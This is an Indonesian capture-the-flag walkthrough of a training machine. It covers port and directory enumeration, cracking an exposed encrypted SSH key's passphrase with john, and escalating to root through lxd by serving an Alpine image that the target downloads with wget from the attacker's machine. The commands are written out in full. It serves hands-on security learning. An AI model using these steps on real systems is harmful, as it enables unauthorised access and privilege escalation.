# Gaming Server : Boot2Root

## Deskripsi
Apakah Anda dapat mengakses server game yang dibangun oleh para amatir tanpa pengalaman dalam pengembangan web dan memanfaatkan sistem deployment-nya?

Target Ip : 10.201.124.193

## Recon
Jadi intinya kita disini disuruh untuk mengakses server game yang dibangun oleh para developer amatir. Dan kita disini diberikan sebuah target Ip. Tentunya kita melakukan [recon](https://anak-biasa.com/2022/12/11/apa-itu-recon/) terlebih dahulu pada jaringan tersebut menggunakan nmap. Perintah pertama yang kita jalankan pada nmap adalah untuk menemukan port apa saja yang terbuka pada alamat tersebut.

Saya menggunakan opsi menampilkan 500 port yang paling umum digunakan dan disini ada muncul dua buah port yang terbuka:

```bash
nmap --top-ports 500 10.201.124.193

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 16:FF:E6:C3:9F:B5 (Unknown)
```

![alt text](./src/image.png)

## Directory Enumeration
Kita coba melihat layanan web yang tersedia terlebih dahulu, dan melakukan pengumpulan informasi juga apakah ada celah untuk kita masuk. Informasi yang berhasil di dapatkan ketika memncari petunjuk pada file robots.txt adalah kita menemukan sebuah file dict.lst yang merupakan sebuah file list, dan mungkin kalau kita coba tebak merupakan sebuah list password jadi kita download saja dulu. Juga kalau kita lihat source code ada sebuah comment yang menarik yang mana ada menyebutkan nama _john_ yang mungkin merupakan salah satu developer disana.
```html

```
Selanjutnya kita lakukan enumerasi direktori web lain menggunakan gobuster dengan perintah :

```bash
gobuster dir -u http://10.201.124.193/ -w Tools/wordlists/dirb/common.txt

===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.htpasswd            (Status: 403) [Size: 278]
/.hta                 (Status: 403) [Size: 278]
/.htaccess            (Status: 403) [Size: 278]
/index.html           (Status: 200) [Size: 2762]
/robots.txt           (Status: 200) [Size: 33]
/secret               (Status: 301) [Size: 315] [--> http://10.201.99.231/secret/]
/server-status        (Status: 403) [Size: 278]
/uploads              (Status: 301) [Size: 316] [--> http://10.201.99.231/uploads/]
Progress: 4614 / 4615 (99.98%)
===============================================================
Finished
===============================================================
```

Yang jadi perhatian kita adalah direktori secret, dan ketika dibuka saya menemukan sebuah file secretKey. 
```bash
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,82823EE792E75948EE2DE731AF1A0547


```
Kalau kita buka terlihat heading yang menunjukkan bahwa file ini merupakan [id_rsa](https://www.ssh.com/academy/ssh-keys), kemudian di bagian bawah ada tulisan _Proc-Type: 4,ENCRYPTED_. Langsung saja mendownloadnya dengan perintah `curl -O http://10.201.124.193/secret/secretKey`. Kemudian kita melakukan password attack menggunakan john the reaper, akan tetapi terlebih dahulu kita ubah file tersebut agar readible untuk john berikut perintah yang digunakan:
```bash
./ssh2john.py secretKey > pswd.hash
john --wordlist=dict.lst pswd.hash

Note: This format may emit false positives, so it will keep trying even after finding a
possible candidate.
Warning: detected hash type "SSH", but the string is also recognized as "ssh-opencl"
Use the "--format=ssh-opencl" option to force loading these as that type instead
Using default input encoding: UTF-8
Loaded 1 password hash (SSH [RSA/DSA/EC/OPENSSH (SSH private keys) 32/64])
Cost 1 (KDF/cipher [0=MD5/AES 1=MD5/3DES 2=Bcrypt/AES]) is 0 for all loaded hashes
Cost 2 (iteration count) is 1 for all loaded hashes
Will run 2 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
letmein          (secretKey)
1g 0:00:00:00 DONE (2025-10-02 01:40) 50.00g/s 22100p/s 22100c/s 22100C/s login
Session completed. 
```
Kita berhasil mendapatkan passpharse/passwordnya jadi langsung saja login ssh menggunakan user john. Oh iya jangan lupa mengubah permission filenya terlebih dahulu.
```bash
john@exploitable:~$ chmod 600 secretKey 
john@exploitable:~$ ssh -i secretKey john@10.201.124.193

Enter passphrase for key 'secretKey': 
Welcome to Ubuntu 18.04.4 LTS (GNU/Linux 4.15.0-76-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Thu Oct  2 02:25:27 UTC 2025

  System load:  0.08              Processes:           98
  Usage of /:   41.1% of 9.78GB   Users logged in:     0
  Memory usage: 16%               IP address for ens5: 10.201.21.86
  Swap usage:   0%


0 packages can be updated.
0 updates are security updates.


Last login: Mon Jul 27 20:17:26 2020 from 10.8.5.10


john@exploitable:~$ ls
user.txt
john@exploitable:~$ cat user.txt 
(flagnya cari sendiri yahh:b)

```
Dan yapppp kita dapat flag untuk usernya

## Privilage Escalation
selanjutnya yang kita lakukan adalah menaikkan permission kita ke root. Pertama-tama yang saya lakukan adalah mengecek versi os yang saya gunakan:

lalu mengecek apakah ada kerentanan privilage escalation pada versi tersebut
![alt text](image2.png)
kita menemukan cara eksploitasi dari [exploitDB](https://www.exploit-db.com/exploits/46978) untuk privilage eskalasinya. Berikut langkah langkahnya:
1. Lakukan weget ke mesin kita
```bash
wget https://raw.githubusercontent.com/saghul/lxd-alpine-builder/master/build-alpine
```
2. Lalu lakukan build dengan permission root
```bash
sudo bash build-alpine
```
3. Jalankan server agar bisa mesin agar mendownload file tr.gz kita
```bash
sudo python3 -m http.server
```
4. Lalu pada mesin target yang sudah kita masuki sebelumnya download filenya
```bash
wget 10.ip.public.kita:8000/alpine-v3.13-x86_64-20210218_0139.tar.gz
```
5. Salin script exploit pada exploit kita tadi ke mesin kita jangan lupa permssion executenya di nyalakan
```bash
nano exploit.sh
chmod +x exploit.sh
```
6. jalankan scriptnya
```bash
./exploit.sh -f alpine-v3.13-x86_64-20210218_0139.tar.gz
```
Dan yappp kita dapat root tinggal cari file root.txt, cari sendiri ajah yahh ak malas jelasin😇